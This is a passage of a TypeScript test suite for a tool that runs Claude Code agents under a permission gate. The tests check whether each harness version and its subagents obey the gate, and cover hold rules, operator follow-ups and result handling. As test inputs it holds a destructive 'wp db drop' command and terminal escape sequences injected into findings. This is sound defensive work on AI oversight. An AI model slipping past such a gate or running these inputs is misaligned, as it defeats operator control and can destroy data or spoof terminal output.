  process.env.DARIUS_RUN = "01INSIDE";
  try {
    const inside = await runCli(runCommand, ["now", "heartbeat", "--project", project, "--on", "host-b"]);
    assert.equal(inside.code, 1);
    assert.equal(inside.stdout, "! run now --on is for a person; a run darius started does not reach other hosts");
    delete process.env.DARIUS_RUN;
    process.env.DARIUS_RUN_POLICY = "/tmp/policy.json";
    assert.equal((await runCli(runCommand, ["resume", "01X", "--project", project, "--on", "host-b"])).code, 1);
    delete process.env.DARIUS_RUN_POLICY;
    assert.equal(existsSync(`${FAKE_SSH_LOG}.words`), false, "no ssh call");

    assert.equal((await runCli(ritualCommand, ["set", "heartbeat", "--project", project, "--host", "host-b"])).code, 0);
    const here = await runCli(runCommand, ["now", "heartbeat", "--project", project, "--on", hostId()]);
    assert.equal(here.code, 1);
    assert.equal(here.stdout, `! heartbeat runs on host-b (pinned): ssh host-b darius run now heartbeat --project ${project}`);
    assert.equal(existsSync(`${FAKE_SSH_LOG}.words`), false, "this host needs no ssh");
  } finally {
    delete process.env.DARIUS_RUN;
    delete process.env.DARIUS_RUN_POLICY;
    process.env.DARIUS_SSH = join(SANDBOX, "no-ssh");
  }
});

test("the gate denies a run verb with --on in every run (0.50.0)", () => {
  for (const line of ["darius run now heartbeat --on host-b", "darius run resume 01X --project p --on=host-b", "env FOO=1 darius run 'now' x --on host-b"]) {
    assert.equal(forwardsRun(line), true, line);
  }
  for (const line of ["darius run now heartbeat", "darius run list --on", "echo run now --only x"]) assert.equal(forwardsRun(line), false, line);
});

// --- gate check per harness version ------------------------------------------------

function checksOf(version: string): LedgerLine[] {
  return linesOf("_global", "harness.checked").filter((line) => line.version === version);
}

async function withFake<T>(env: { version: string; check?: string }, body: () => Promise<T>): Promise<T> {
  process.env.FAKE_CLAUDE_VERSION = env.version;
  if (env.check === undefined) delete process.env.FAKE_CLAUDE_CHECK;
  else process.env.FAKE_CLAUDE_CHECK = env.check;
  try {
    return await body();
  } finally {
    delete process.env.FAKE_CLAUDE_VERSION;
    delete process.env.FAKE_CLAUDE_CHECK;
  }
}

test("run-due checks a new harness version once before its first run; a passed check lets the ritual run", async () => {
  process.env.FAKE_CLAUDE_MODE = "complete";
  await withFake({ version: "2.1.901", check: "obey" }, async () => {
    seedRitual("hc-pass");
    const first = await runDueJson("hc-pass");
    assert.equal(first.code, 0, JSON.stringify(first.report));
    assert.equal(ritualsOf(first.report)[0]?.end, "complete");
    assert.equal(first.report.harnessChecks?.[0]?.outcome, "passed");
    const checks = checksOf("2.1.901");
    assert.equal(checks.length, 1);
    assert.equal(checks[0]?.outcome, "passed");
    assert.equal(checks[0]?.subagents, "passed", "the gate judged the subagent's call");
    assert.equal(checks[0]?.host, hostId());
    assert.equal(checks[0]?.cost_usd, 0.0004);

    const checkRun = String(checks[0]?.run);
    const argv = fakeArgv(checkRun);
    assert.ok(argv.includes("--dangerously-skip-permissions"), "the check runs with permissions skipped");
    assert.deepEqual(flagValues(argv, "--model"), ["haiku"]);
    assert.match(argv[1] ?? "", /touch \/\S+\/marker .*Agent tool.*touch \/\S+\/marker-subagent/u);
    const gateLog = readFileSync(join(openProject("_global").root, "runs", checkRun, "gate.jsonl"), "utf8");
    assert.match(gateLog, /"class":"shell","verdict":"deny"/u, "the gate log shows the denied touch");
    assert.match(gateLog, /"tool":"Agent","class":"agent","verdict":"allow"/u, "the check may start its subagent");
    assert.match(gateLog, /"verdict":"deny".*"agent":"fake-sub"/u, "and the gate judged the subagent's touch");

    seedRitual("hc-pass-2");
    const second = await runDueJson("hc-pass-2");
    assert.equal(ritualsOf(second.report)[0]?.end, "complete");
    assert.equal(second.report.harnessChecks, undefined);
    assert.equal(checksOf("2.1.901").length, 1, "a passed version is not checked again");
  });
});

test("a harness that ignores its gate fails the check: its rituals skip as harness-unchecked, no retry the same day, a check by hand unlocks it", async () => {
  process.env.FAKE_CLAUDE_MODE = "complete";
  await withFake({ version: "2.1.902", check: "ignore" }, async () => {
    seedRitual("hc-fail");
    const first = await runDueJson("hc-fail");
    assert.equal(first.report.ok, false);
    const entry = ritualsOf(first.report)[0];
    assert.equal(entry?.reason, "harness-unchecked");
    assert.match(entry?.detail ?? "", /claude 2\.1\.902: the gate check was failed: the marker exists, and the gate saw no shell call; run darius harness check claude/u);
    assert.equal(linesOf("hc-fail", "run.started").length, 0, "no run starts");

    const again = await runDueJson("hc-fail");
    assert.match(ritualsOf(again.report)[0]?.detail ?? "", /was failed today/u);
    assert.equal(checksOf("2.1.902").length, 1, "run-due does not check again the same day");

    process.env.FAKE_CLAUDE_CHECK = "obey";
    const byHand = await runCli(harnessCommand, ["check", "claude"]);
    assert.equal(byHand.code, 0, byHand.stdout);
    assert.match(byHand.stdout, /✓ claude 2\.1\.902: gate check passed, subagents passed on /u);
    const after = await runDueJson("hc-fail");
    assert.equal(ritualsOf(after.report)[0]?.end, "complete");
  });
});

test("harness check: a model that never calls the tool is inconclusive (exit 3); harness list shows the latest check per version", async () => {
  await withFake({ version: "2.1.903", check: "silent" }, async () => {
    const result = await runCli(harnessCommand, ["check", "--json"]);
    assert.equal(result.code, 3);
    const parsed = JSON.parse(result.stdout);
    assert.equal(parsed.outcome, "inconclusive");
    assert.match(parsed.detail, /the model made no shell call/u);
    const listed = await runCli(harnessCommand, ["list"]);
    assert.match(listed.stdout, /! claude 2\.1\.903 on \S+: inconclusive/u);
    const unknown = await runCli(harnessCommand, ["check", "codex"]).catch((cause: unknown) => cause);
    assert.match(String(unknown), /unknown harness "codex"/u);
  });
});

test("a dry run names the pending check and spends nothing; an unreadable version skips as harness-unchecked", async () => {
  await withFake({ version: "2.1.904" }, async () => {
    seedRitual("hc-dry");
    const dry = await runDueJson("hc-dry", ["--dry-run"]);
    const entry = ritualsOf(dry.report)[0];
    assert.equal(entry?.action, "would-start");
    assert.deepEqual(entry?.warnings, [NO_KEY_WARNING, "would check claude 2.1.904 first"]);
    assert.equal(checksOf("2.1.904").length, 0);
    const text = await runCli(runDueCommand, ["--unattended", "--project", "hc-dry", "--dry-run"]);
    assert.match(text.stdout, /heartbeat: due, would start with claude, built-in profile, headless, plan login \(dry run\); warning: no key is set, this run uses the Claude plan login; .*; warning: would check claude 2\.1\.904 first/u);
  });
  await withFake({ version: "garbage" }, async () => {
    seedRitual("hc-garbage");
    const report = await runDueJson("hc-garbage");
    const entry = ritualsOf(report.report)[0];
    assert.equal(entry?.reason, "harness-unchecked");
    assert.match(entry?.detail ?? "", /cannot read the claude version: .* gave no version/u);
  });
});

test("policy-check writes every decision to gate.jsonl next to the policy file", async () => {
  const project = "pc-gate-log";
  const { policyFile } = seedRunningRun(project, "report");
  const dir = mkdtempSync(join(SANDBOX, "gate-log-"));
  const moved = join(dir, "policy.json");
  writeFileSync(moved, readFileSync(policyFile, "utf8"));
  await runCli(policyCheckCommand, ["--policy", moved], bashHook("date"));
  await runCli(policyCheckCommand, ["--policy", moved], bashHook("git commit -m x"));
  await runCli(policyCheckCommand, ["--policy", moved, "--preflight"], bashHook("date"));
  const lines = readFileSync(join(dir, "gate.jsonl"), "utf8").trim().split("\n").map((line) => JSON.parse(line));
  assert.equal(lines.length, 2, "the preflight writes nothing");
  assert.deepEqual([lines[0].tool, lines[0].class, lines[0].verdict, lines[0].command], ["Bash", "shell", "allow", "date"]);
  assert.equal(lines[1].verdict, "hold");
  assert.match(lines[1].reason, /report mode denies write verbs/u);
});

test("policy-check with on_hold deny: the call is denied, the run is not held, gate.jsonl names the pattern (0.66.0)", async () => {
  const project = "pc-on-hold-deny";
  const { policyFile } = seedRunningRun(project, "act");
  const policy = JSON.parse(readFileSync(policyFile, "utf8"));
  writeFileSync(policyFile, JSON.stringify({ ...policy, hold: ["\\bwp\\s"], on_hold: "deny" }));
  const denied = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("wp db drop"));
  assert.equal(denied.code, 2);
  assert.match(denied.stdout, /outside this run's scope \(hold rule: \\\\bwp\\\\s\)/u);
  assert.doesNotMatch(denied.stdout, /is held/u);
  assert.equal(linesOf(project, "run.held").length, 0, "no hold");
  const after = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("date"));
  assert.deepEqual([after.code, after.stdout], [0, ""], "the run goes on");
  const lines = readFileSync(join(dirname(policyFile), "gate.jsonl"), "utf8").trim().split("\n").map((line) => JSON.parse(line));
  const row = lines.find((line) => line.command === "wp db drop");
  assert.deepEqual([row?.verdict, row?.hold_pattern, row?.hold_cause], ["deny", "\\bwp\\s", "hold-rule"]);
  writeFileSync(policyFile, JSON.stringify({ ...policy, on_hold: "stop" }));
  assert.throws(() => readRunPolicy(policyFile), /on_hold must be "deny" or absent/u);
});

test("the text report names each gate check, and a check is never all quiet", () => {
  const report: BatchReport = {
    ok: false,
    date: "2026-09-30",
    host: "host-a",
    dryRun: false,
    projects: [],
    errors: [],
    harnessChecks: [
      { harness: "claude", version: "2.1.905", outcome: "passed", subagents: "passed", costUsd: 0.004 },
      { harness: "claude", version: "2.1.906", outcome: "failed", subagents: "inconclusive", detail: "the harness ran a shell call its gate denied" },
    ],
  };
  const text = formatReport(report, "digest").join("\n");
  assert.match(text, /✓ claude 2\.1\.905: gate check passed, subagents passed on host-a \(\$0\.0040\)/u);
  assert.match(text, /! claude 2\.1\.906: gate check failed on host-a: the harness ran a shell call its gate denied/u);
  assert.doesNotMatch(text, /all quiet/u);
});

function policyOf(project: string, run: string): { may: string[]; gate?: string } {
  return JSON.parse(readFileSync(join(openProject(project).root, "runs", run, "policy.json"), "utf8"));
}

test("a subagent that escapes its gate fails the check; a check without the subagent step passes with subagents not proven", async () => {
  await withFake({ version: "2.1.908", check: "ignore-sub" }, async () => {
    const failed = await runCli(harnessCommand, ["check", "--json"]);
    assert.equal(failed.code, 1);
    assert.match(JSON.parse(failed.stdout).detail, /a subagent created its marker, and the gate saw no shell call from it/u);
  });
  await withFake({ version: "2.1.909", check: "obey-main" }, async () => {
    const main = await runCli(harnessCommand, ["check"]);
    assert.equal(main.code, 0);
    assert.match(main.stdout, /✓ claude 2\.1\.909: gate check passed, subagents not proven on /u);
  });
});

test("a ritual whose may names Agent gets subagents only after a check proved them on this host", async () => {
  process.env.FAKE_CLAUDE_MODE = "complete";
  const withAgent: Policy = { ...HEARTBEAT_POLICY, may: [...HEARTBEAT_POLICY.may, "Agent"] };

  // The seeded check of the default version has no subagent proof.
  seedRitual("sa-unproven", { policy: withAgent });
  const unproven = await runDueJson("sa-unproven");
  const first = ritualsOf(unproven.report)[0];
  assert.equal(first?.end, "complete");
  assert.match(first?.warnings?.join(" ") ?? "", /subagents off: the gate check of claude 2\.1\.999 on this host did not prove them; run darius harness check claude/u);
  const run1 = first?.run ?? "";
  assert.deepEqual(policyOf("sa-unproven", run1).may, HEARTBEAT_POLICY.may, "the run's policy drops Agent");
  assert.ok(flagValues(fakeArgv(run1), "--disallowedTools").includes("Agent"));
  assert.doesNotMatch(readFileSync(join(openProject("sa-unproven").root, "runs", run1, "prompt.md"), "utf8"), /## Subagents/u);

  await withFake({ version: "2.1.910", check: "obey" }, async () => {
    seedRitual("sa-proven", { policy: withAgent });
    const proven = await runDueJson("sa-proven");
    const entry = ritualsOf(proven.report)[0];
    assert.equal(entry?.end, "complete");
    assert.deepEqual(entry?.warnings, [NO_KEY_WARNING], "no key: the plan login, with its one warning");
    const run2 = entry?.run ?? "";
    const runPolicy = policyOf("sa-proven", run2);
    assert.ok(runPolicy.may.includes("Agent"));
    assert.equal(runPolicy.gate, "full");
    assert.equal(flagValues(fakeArgv(run2), "--disallowedTools").includes("Agent"), false);
    const prompt = readFileSync(join(openProject("sa-proven").root, "runs", run2, "prompt.md"), "utf8");
    assert.match(prompt, /## Subagents\n\nYou may start subagents with the Agent tool/u);
    assert.match(prompt, /Wait for the result of every subagent before you run `darius run complete`/u);
  });
});

// --- run results (0.22.0) -------------------------------------------------------------

function completedLine(project: string, run: string): LedgerLine | undefined {
  return linesOf(project, "run.completed").find((line) => line.run === run);
}

test("a launched run hands in a result: the block leaves the findings, the counts go on the ledger line", async () => {
  process.env.FAKE_CLAUDE_MODE = "complete";
  seedRitual("res-ok");
  const { report } = await runDueJson("res-ok");
  const run = ritualsOf(report)[0]?.run ?? "";
  const runDir = join(openProject("res-ok").root, "runs", run);
  assert.equal(JSON.parse(readFileSync(join(runDir, "policy.json"), "utf8")).result, "required");
  const prompt = readFileSync(join(runDir, "prompt.md"), "utf8");
  assert.match(prompt, /## Result\n\nEnd your findings with exactly one fenced block whose info string is `darius-result`/u);
  const line = completedLine("res-ok", run);
  assert.deepEqual(line?.result, { status: "ok", questions: 0, open: { critical: 0, high: 0, medium: 0, low: 0, info: 0 }, fixed: 0 });
  const project = openProject("res-ok");
  assert.equal(getBlobText(project, String(line?.findings_sha)), "heartbeat ok\n", "the block is cut out of the findings");
  assert.equal(JSON.parse(getBlobText(project, String(line?.result_sha)) ?? "{}").summary, "heartbeat ok");
});

test("a result with a question: the report says so, and run ack records the decision", async () => {
  process.env.FAKE_CLAUDE_MODE = "complete";
  process.env.FAKE_CLAUDE_RESULT = JSON.stringify({ v: 1, status: "ok", summary: "one card to decide", questions: [{ text: "Delete the card?", recommendation: "Yes." }] });
  try {
    seedRitual("res-asks");
    const { report } = await runDueJson("res-asks");
    const entry = ritualsOf(report)[0];
    assert.equal(entry?.end, "complete");
    const run = entry?.run ?? "";
    const summary = readSummary(completedLine("res-asks", run)?.result);
    assert.equal(summary?.status, "attention", "a question raises the status");
    const started: RitualEntry = { slug: "heartbeat", action: "started", run, end: "complete" };
    if (summary !== null) started.result = summary;
    const asked: BatchReport = {
      ok: true,
      date: "2026-09-30",
      host: "host-a",
      dryRun: false,
      errors: [],
      projects: [{ project: "res-asks", syncBefore: "ok", syncAfter: "ok", rituals: [started] }],
    };
    const text = formatReport(asked, "news").join("\n");
    assert.match(text, /complete, asks 1 question: read them on the run page, then darius run ack \S+ --note "your decision" --project res-asks/u);
    const ack = await runCli(runCommand, ["ack", run, "--project", "res-asks", "--note", "deleted it"]);
    assert.equal(ack.code, 0, ack.stdout);
    assert.equal(linesOf("res-asks", "run.acknowledged")[0]?.note, "deleted it");
  } finally {
    delete process.env.FAKE_CLAUDE_RESULT;
  }
});

test("a handoff note and the operator's answer reach the next run's prompt; a crashed run leaves them in place", async () => {
  const project = "res-handoff";
  const note = "Check post 7 again. The card on post 9 waits for the operator.";
  const promptOf = (run: string): string => readFileSync(join(openProject(project).root, "runs", run, "prompt.md"), "utf8");
  const runNow = async (): Promise<string> =>
    JSON.parse((await runCli(runCommand, ["now", "heartbeat", "--project", project, "--json"])).stdout).projects[0].rituals[0].run;
  process.env.FAKE_CLAUDE_MODE = "complete";
  process.env.FAKE_CLAUDE_RESULT = JSON.stringify({ v: 1, status: "ok", summary: "one card to decide", questions: [{ text: "Delete the card?" }], handoff: note });
  try {
    seedRitual(project);
    const first = ritualsOf((await runDueJson(project)).report)[0]?.run ?? "";
    assert.equal(completedLine(project, first)?.handoff, note, "the note goes on the ledger line");
    assert.doesNotMatch(promptOf(first), /## Handoff/u, "the first run gets nothing");
    assert.equal((await runCli(runCommand, ["ack", first, "--project", project, "--note", "yes, delete it"])).code, 0);

    process.env.FAKE_CLAUDE_MODE = "silent";
    const crashed = await runNow();
    assert.equal(completedLine(project, crashed)?.outcome, "failed");
    process.env.FAKE_CLAUDE_MODE = "complete";
    delete process.env.FAKE_CLAUDE_RESULT;
    const third = await runNow();
    for (const run of [crashed, third]) {
      const prompt = promptOf(run);
      assert.match(prompt, new RegExp(`## Handoff from the previous run\n\nThe previous run of this ritual \\(run ${first}, completed `, "u"));
      assert.match(prompt, /Its note: Check post 7 again\. The card on post 9 waits for the operator\./u);
      assert.match(prompt, /Operator answers not yet used \(oldest first, the newest wins\):\nRun \S+ \(\d{4}-\d{2}-\d{2}\), answered by \S+ on \d{4}-\d{2}-\d{2}:\nQ1: Delete the card\? \/ see the note\nNote: yes, delete it/u);
      assert.ok(prompt.indexOf("## Handoff") < prompt.indexOf("## Protocol"), "the handoff comes before the protocol");
    }
    const ackId = String(linesOf(project, "run.acknowledged")[0]?.id);
    const startedOf = (run: string): LedgerLine | undefined => linesOf(project, "run.started").find((line) => line.run === run);
    assert.deepEqual([startedOf(crashed)?.answers_read, startedOf(third)?.answers_read], [[ackId], [ackId]], "both runs record what they read");
    const store = openProject(project);
    const after = latestHandoff(store, readLedger(store), "heartbeat");
    assert.deepEqual(after?.answers, [], "the third run completed, so the answer is delivered");
    assert.equal(after?.recent.length, 1, "it stays in the prompt as decided for 14 days");
    assert.equal(after?.note, null, "a result without a note passes no note on");
  } finally {
    delete process.env.FAKE_CLAUDE_RESULT;
  }
});

test("open findings reach the next run's prompt and `run start`; the first run has none", async () => {
  const project = "res-findings";
  const promptOf = (run: string): string => readFileSync(join(openProject(project).root, "runs", run, "prompt.md"), "utf8");
  const runNow = async (): Promise<string> =>
    JSON.parse((await runCli(runCommand, ["now", "heartbeat", "--project", project, "--json"])).stdout).projects[0].rituals[0].run;
  process.env.FAKE_CLAUDE_MODE = "complete";
  process.env.FAKE_CLAUDE_RESULT = JSON.stringify({
    v: 1,
    status: "ok",
    summary: "two findings",
    items: [
      { key: "link-12", title: "Broken link", severity: "high", state: "needs-code", target: "page 12" },
      { key: "banner-3", title: "Old banner", severity: "low", state: "open" },
      { key: "known-1", title: "Known quirk", severity: "low", state: "open" },
    ],
  });
  try {
    seedRitual(project);
    const first = ritualsOf((await runDueJson(project)).report)[0]?.run ?? "";
    assert.doesNotMatch(promptOf(first), /## Open findings/u, "the first run has nothing to re-check");
    const closed = await runCli(findingCommand, ["close", "known-1", "--project", project, "--note", "tracked elsewhere"]);
    assert.equal(closed.code, 0, closed.stdout);
    process.env.FAKE_CLAUDE_RESULT = JSON.stringify({ v: 1, status: "ok", summary: "one left", items: [{ key: "link-12", title: "Broken link", severity: "high", state: "needs-code", target: "page 12" }] });
    const second = await runNow();
    const prompt = promptOf(second);
    assert.match(prompt, /## Open findings\n\ndarius tracks these findings across runs\. Re-check each one and report it again with the same key/u);
    assert.match(prompt, /^- \{link-12\} high needs-code: Broken link \[page 12\] \(since \d{4}-\d{2}-\d{2}\)$/mu);
    assert.match(prompt, /^- \{banner-3\} low open: Old banner \(since \d{4}-\d{2}-\d{2}\)$/mu);
    assert.match(prompt, /Closed by the operator, do not report again unless worse: \{known-1\}/u);
    assert.ok(prompt.indexOf("## Open findings") < prompt.indexOf("## Protocol"), "the section comes before the protocol");
    assert.match(prompt, /`key` \(at most 120 characters/u, "the result format documents the key");

    process.env.FAKE_CLAUDE_MODE = "silent";
    await runNow();
    const started = await runCli(runCommand, ["start", "heartbeat", "--project", project]);
    assert.match(started.stdout, /## Open findings\n\ndarius tracks these findings/u, "run start prints them too");
    assert.match(started.stdout, /\{link-12\} high needs-code/u);
  } finally {
    delete process.env.FAKE_CLAUDE_RESULT;
  }
});

test("an invalid block keeps the run open; if the model gives up, the failure keeps what it sent", async () => {
  process.env.FAKE_CLAUDE_MODE = "complete";
  process.env.FAKE_CLAUDE_RESULT = '{"v": 1, "status": "fine"}';
  try {
    seedRitual("res-bad");
    const { report } = await runDueJson("res-bad");
    const entry = ritualsOf(report)[0];
    assert.equal(entry?.end, "failed", "the fake gave up after the refusal");
    const run = entry?.run ?? "";
    const runDir = join(openProject("res-bad").root, "runs", run);
    assert.match(readFileSync(join(runDir, "findings-rejected.md"), "utf8"), /heartbeat ok/u);
    const blob = JSON.parse(getBlobText(openProject("res-bad"), String(completedLine("res-bad", run)?.findings_sha)) ?? "{}");
    assert.match(blob.rejected_findings, /"status": "fine"/u);
  } finally {
    delete process.env.FAKE_CLAUDE_RESULT;
  }
});

test("a by-hand run may hand in a block, which must then be valid; a failed run is recorded whatever its block says", async () => {
  seedRitual("res-hand");
  const start = async (): Promise<string> => JSON.parse((await runCli(runCommand, ["start", "heartbeat", "--project", "res-hand", "--json"])).stdout).run;
  const plain = await start();
  const done = await runCli(runCommand, ["complete", plain, "--project", "res-hand", "--outcome", "complete", "--findings-stdin"], "no block\n");
  assert.equal(done.code, 0, "no block is fine by hand");
  const bad = await start();
  const refused = await runCli(runCommand, ["complete", bad, "--project", "res-hand", "--outcome", "complete", "--findings-stdin"], "x\n```darius-result\n{}\n```\n");
  assert.equal(refused.code, 1);
  assert.match(refused.stdout, /refused the findings of run \S+: the run stays open/u);
  assert.match(refused.stdout, /- v: must be 1/u);
  assert.match(refused.stdout, /- result.summary: needs a non-empty string/u);
  const failed = await runCli(runCommand, ["complete", bad, "--project", "res-hand", "--outcome", "failed", "--findings-stdin"], "x\n```darius-result\n{}\n```\n");
  assert.equal(failed.code, 0, "a failure is recorded whatever its block says");
  assert.match(getBlobText(openProject("res-hand"), String(completedLine("res-hand", bad)?.findings_sha)) ?? "", /darius-result/u);
});

test("an act ritual with subagents skips as subagents-unproven when the check did not prove them", async () => {
  process.env.FAKE_CLAUDE_MODE = "complete";
  seedRitual("sa-act", { policy: { ...HEARTBEAT_POLICY, mode: "act", may: [...HEARTBEAT_POLICY.may, "Agent"] } });
  const { report } = await runDueJson("sa-act");
  const entry = ritualsOf(report)[0];
  assert.equal(entry?.reason, "subagents-unproven");
  assert.match(entry?.detail ?? "", /needs the gate check of claude 2\.1\.999 to prove them on this host; run darius harness check claude/u);
  assert.equal(report.ok, false, "a failing skip");
});

test("run show prints a run's facts, its result and its findings; run list carries the result counts", async () => {
  seedRitual("res-show");
  const run = JSON.parse((await runCli(runCommand, ["start", "heartbeat", "--project", "res-show", "--json"])).stdout).run;
  const findings = [
    "# Check",
    "",
    "One card is stale.",
    "",
    "```darius-result",
    JSON.stringify({ v: 1, status: "ok", summary: "one stale card", items: [{ title: "Stale card", severity: "medium", state: "needs-decision", group: "site-c", target: "post 32454", key: "card-32454" }], questions: [{ text: "Delete it?", recommendation: "Yes.", commands: ["pnpm -C tools cli cards delete 32454"] }] }),
    "```",
  ].join("\n");
  const chained = findings.replace("pnpm -C tools cli cards delete 32454", "cd tools && pnpm cli cards delete 32454");
  const refusedChain = await runCli(runCommand, ["complete", run, "--project", "res-show", "--outcome", "complete", "--findings-stdin"], chained);
  assert.equal(refusedChain.code, 1, "a command line that is not one plain command is refused");
  assert.match(refusedChain.stdout, /questions\[0\]\.commands\[0\]: not one plain command/u);
  const done = await runCli(runCommand, ["complete", run, "--project", "res-show", "--outcome", "complete", "--findings-stdin"], findings);
  assert.equal(done.code, 0, done.stdout);
  assert.match(done.stdout, /result attention, 1 question\(s\) for the operator, 1 open item\(s\)/u);
  const text = await runCli(runCommand, ["show", run, "--project", "res-show"]);
  assert.match(text.stdout, /Result: attention\. one stale card/u);
  assert.match(text.stdout, /question 1: Delete it\? \(recommended: Yes\.\)\n {4}run: pnpm -C tools cli cards delete 32454\n/u);
  assert.match(text.stdout, /medium needs-decision: Stale card \[site-c, post 32454\] \{card-32454\}\n/u);
  assert.match(text.stdout, /# Check\n\nOne card is stale\./u);
  assert.doesNotMatch(text.stdout, /```darius-result/u, "the block is not in the findings");
  const json = JSON.parse((await runCli(runCommand, ["show", run, "--project", "res-show", "--json"])).stdout);
  assert.equal(json.result.items[0].target, "post 32454");
  const listed = JSON.parse((await runCli(runCommand, ["list", "--project", "res-show", "--json"])).stdout);
  assert.equal(listed.runs[0].result.questions, 1);
  await assert.rejects(runCli(runCommand, ["show", "01NOPE", "--project", "res-show"]), /no run '01NOPE'/u);
});

test("run show strips control characters from store text: a run's escapes never reach the terminal", async () => {
  seedRitual("res-show-esc");
  const run = JSON.parse((await runCli(runCommand, ["start", "heartbeat", "--project", "res-show-esc", "--json"])).stdout).run;
  const findings = [
    "# Check\u001b]0;owned\u0007",
    "\u001b[2Jcleared\u009b31m‮flipped",
    "",
    "```darius-result",
    JSON.stringify({ v: 1, status: "ok", summary: "fine\u001b[31m red", items: [{ title: "Card\u001b[5m", severity: "low", state: "open" }] }),
    "```",
  ].join("\n");
  const done = await runCli(runCommand, ["complete", run, "--project", "res-show-esc", "--outcome", "complete", "--findings-stdin"], findings);
  assert.equal(done.code, 0, done.stdout);
  const text = (await runCli(runCommand, ["show", run, "--project", "res-show-esc"])).stdout;
  const controls = [...text].filter((char) => {
    const code = char.codePointAt(0) ?? 0;
    return (code < 0x20 && char !== "\n") || (code >= 0x7f && code <= 0x9f) || code === 0x20_2e;
  });
  assert.deepEqual(controls, [], JSON.stringify(text));
  assert.match(text, /# Check\]0;owned\n\[2Jcleared31mflipped/u);
  const json = JSON.parse((await runCli(runCommand, ["show", run, "--project", "res-show-esc", "--json"])).stdout);
  assert.ok(String(json.findings).includes("\u001b]0;owned"), "--json keeps the text as stored; JSON escapes it");
});

test("a harness that is not on PATH says how to fix it", async () => {
  const { launchHeadless } = await import("../src/surface/headless.ts");
  const result = await launchHeadless({ bin: "claude-not-installed-here", argv: [], cwd: tmpdir(), env: {}, timeoutMs: 5_000 });
  assert.equal(result.spawnError, "claude-not-installed-here is not on PATH: install claude-not-installed-here or set the profile's command");
  const { spawnFailure } = await import("../src/surface/headless.ts");
  assert.match(spawnFailure("/usr/bin/claude", new Error("spawn /usr/bin/claude ENOENT")), /^claude is not on PATH: install Claude Code or set the profile's command$/u);
});

// --- run follow-up (0.47.0) ---------------------------------------------------------------

// A suite run inside a darius run must not see its own run: follow-up refuses there.
delete process.env.DARIUS_RUN;
delete process.env.DARIUS_RUN_POLICY;

const FOLLOW_UP_RESULT = {
  v: 1,
  status: "attention",
  summary: "one push waits",
  items: [{ title: "Branch not pushed", severity: "medium", state: "needs-decision", target: "main", key: "main-not-pushed" }],
  actions: [{ text: "Checked the branch", state: "done" }],
  questions: [
    { text: "Push main now?", recommendation: "Yes.", commands: ["git push origin main"] },
    { text: "Delete the old branch?" },
  ],
};

/** A linked act ritual with a complete run whose result asks two questions; the first lists a hold-listed command. */
async function seedParent(project: string, opts: { marker?: string; mode?: Policy["mode"]; link?: boolean; result?: object; policy?: Partial<Policy>; followUp?: "headless" } = {}): Promise<string> {
  if (opts.link !== false) linkedCheckout(project, opts.marker ?? "");
  const seeded: Parameters<typeof seedRitual>[1] = { policy: { ...HEARTBEAT_POLICY, mode: opts.mode ?? "act", ...opts.policy } };
  if (opts.followUp !== undefined) seeded.followUp = opts.followUp;
  seedRitual(project, seeded);
  const run: string = JSON.parse((await runCli(runCommand, ["start", "heartbeat", "--project", project, "--json"])).stdout).run;
  const findings = `# Check\n\n\`\`\`darius-result\n${JSON.stringify(opts.result ?? FOLLOW_UP_RESULT)}\n\`\`\`\n`;
  const done = await runCli(runCommand, ["complete", run, "--project", project, "--outcome", "complete", "--findings-stdin"], findings);
  assert.equal(done.code, 0, done.stdout);
  return run;
}

function followUp(parent: string, project: string, extra: string[]): Promise<CliRun> {
  return runCli(runCommand, ["follow-up", parent, "--project", project, "--json", ...extra]);
}

test("run follow-up starts a new attended run of the ritual that may run the approved lines; the parent is acknowledged and linked", async () => {
  const project = "fu-happy";
  const marker = 'v = 2\n[profiles.fu]\nmodel = "opus"\npermissions = "skip"\n[defaults]\nfollow_up = "fu"\n';
  const parent = await seedParent(project, { marker });
  process.env.FAKE_CLAUDE_MODE = "complete";
  const result = await withFakeHerdr({}, () => followUp(parent, project, ["--approve", "1", "--grant", "date", "--note", "push it"]));
  assert.equal(result.code, 0, result.stdout + result.stderr);
  const entry: ProfiledEntry | undefined = JSON.parse(result.stdout).projects[0].rituals[0];
  assert.equal(entry?.action, "started");
  assert.equal(entry?.end, "complete");
  assert.equal(entry?.surface, "herdr", "attended: a herdr tab");
  assert.equal(entry?.profile, "fu", "[defaults] follow_up of the checkout");
  const child = entry?.run ?? "";
  assert.notEqual(child, parent, "a new run, not the parent");
  assert.ok(herdrCalls().some((line) => line.startsWith("tab create")));

  const started = linesOf(project, "run.started").find((line) => line.run === child);
  assert.equal(started?.follow_up_of, parent);
  assert.deepEqual(started?.approved, [1]);
  assert.deepEqual(started?.grants, ["git push origin main", "date"]);
  assert.equal(started?.note, "push it", "0.88.0: the operator note is on the run.started line");
  const runDir = join(openProject(project).root, "runs", child);
  const policy = JSON.parse(readFileSync(join(runDir, "policy.json"), "utf8"));
  assert.deepEqual(policy.grants, ["git push origin main", "date"]);
  assert.equal(policy.follow_up_of, parent);
  assert.equal(policy.gate, "full");
  const prompt = readFileSync(join(runDir, "prompt.md"), "utf8");
  assert.match(prompt, new RegExp(`## Follow-up\n\nThis run follows up run ${parent}\\. Its summary: one push waits`, "u"));
  assert.match(prompt, /Approved question 1: Push main now\? Recommended: Yes\.\nOperator note: push it/u);
  assert.match(prompt, /```bash\ngit push origin main\ndate\n```/u);
  assert.match(prompt, /- medium needs-decision: Branch not pushed \[main\] \{main-not-pushed\}/u);
  assert.doesNotMatch(prompt, /## Open findings/u, "a follow-up lists no open findings: it reports only what it changed");
  assert.match(prompt, /- done: Checked the branch/u);
  assert.match(prompt, /Run the granted lines as written, then verify each result\. Anything else holds as usual\. In your result, report only the items you changed or re-checked, with the key of the parent's item when it has one\. Do not repeat the parent's other items\./u);
  assert.ok(prompt.indexOf("## Follow-up") < prompt.indexOf("## Protocol"));

  const acks = linesOf(project, "run.acknowledged");
  assert.equal(acks.length, 1);
  assert.equal(acks[0]?.run, parent);
  assert.equal(acks[0]?.note, `follow-up ${child}, approved 1`);

  const checkout = join(SANDBOX, `${project}-checkout`);
  assert.equal(policy.cwd, checkout, "the run's dir, for the grants");
  assert.equal(started?.policy_sha, sha256Hex(readFileSync(join(runDir, "policy.json"), "utf8")), "run.started records the policy's sha256");
  // A `_sha` key names a blob, and sync pushes every blob a line names: the policy must be in the store.
  assert.equal(getBlobText(openProject(project), String(started?.policy_sha)), readFileSync(join(runDir, "policy.json"), "utf8"), "the policy is a blob in the store");
  assert.match(prompt, /Do not cd: a granted line names its dir with a flag\./u);
